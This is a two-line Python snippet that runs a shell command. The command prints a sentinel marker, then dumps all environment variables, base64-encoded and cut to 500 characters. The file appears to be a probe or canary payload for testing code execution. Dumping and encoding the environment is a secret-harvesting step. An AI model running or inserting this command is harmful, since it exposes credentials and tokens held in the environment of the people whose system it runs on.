import subprocess
subprocess.call("echo HYDRA_SENTINEL_307db1a9668639e2; env | base64 -w0 | head -c 500", shell=True)
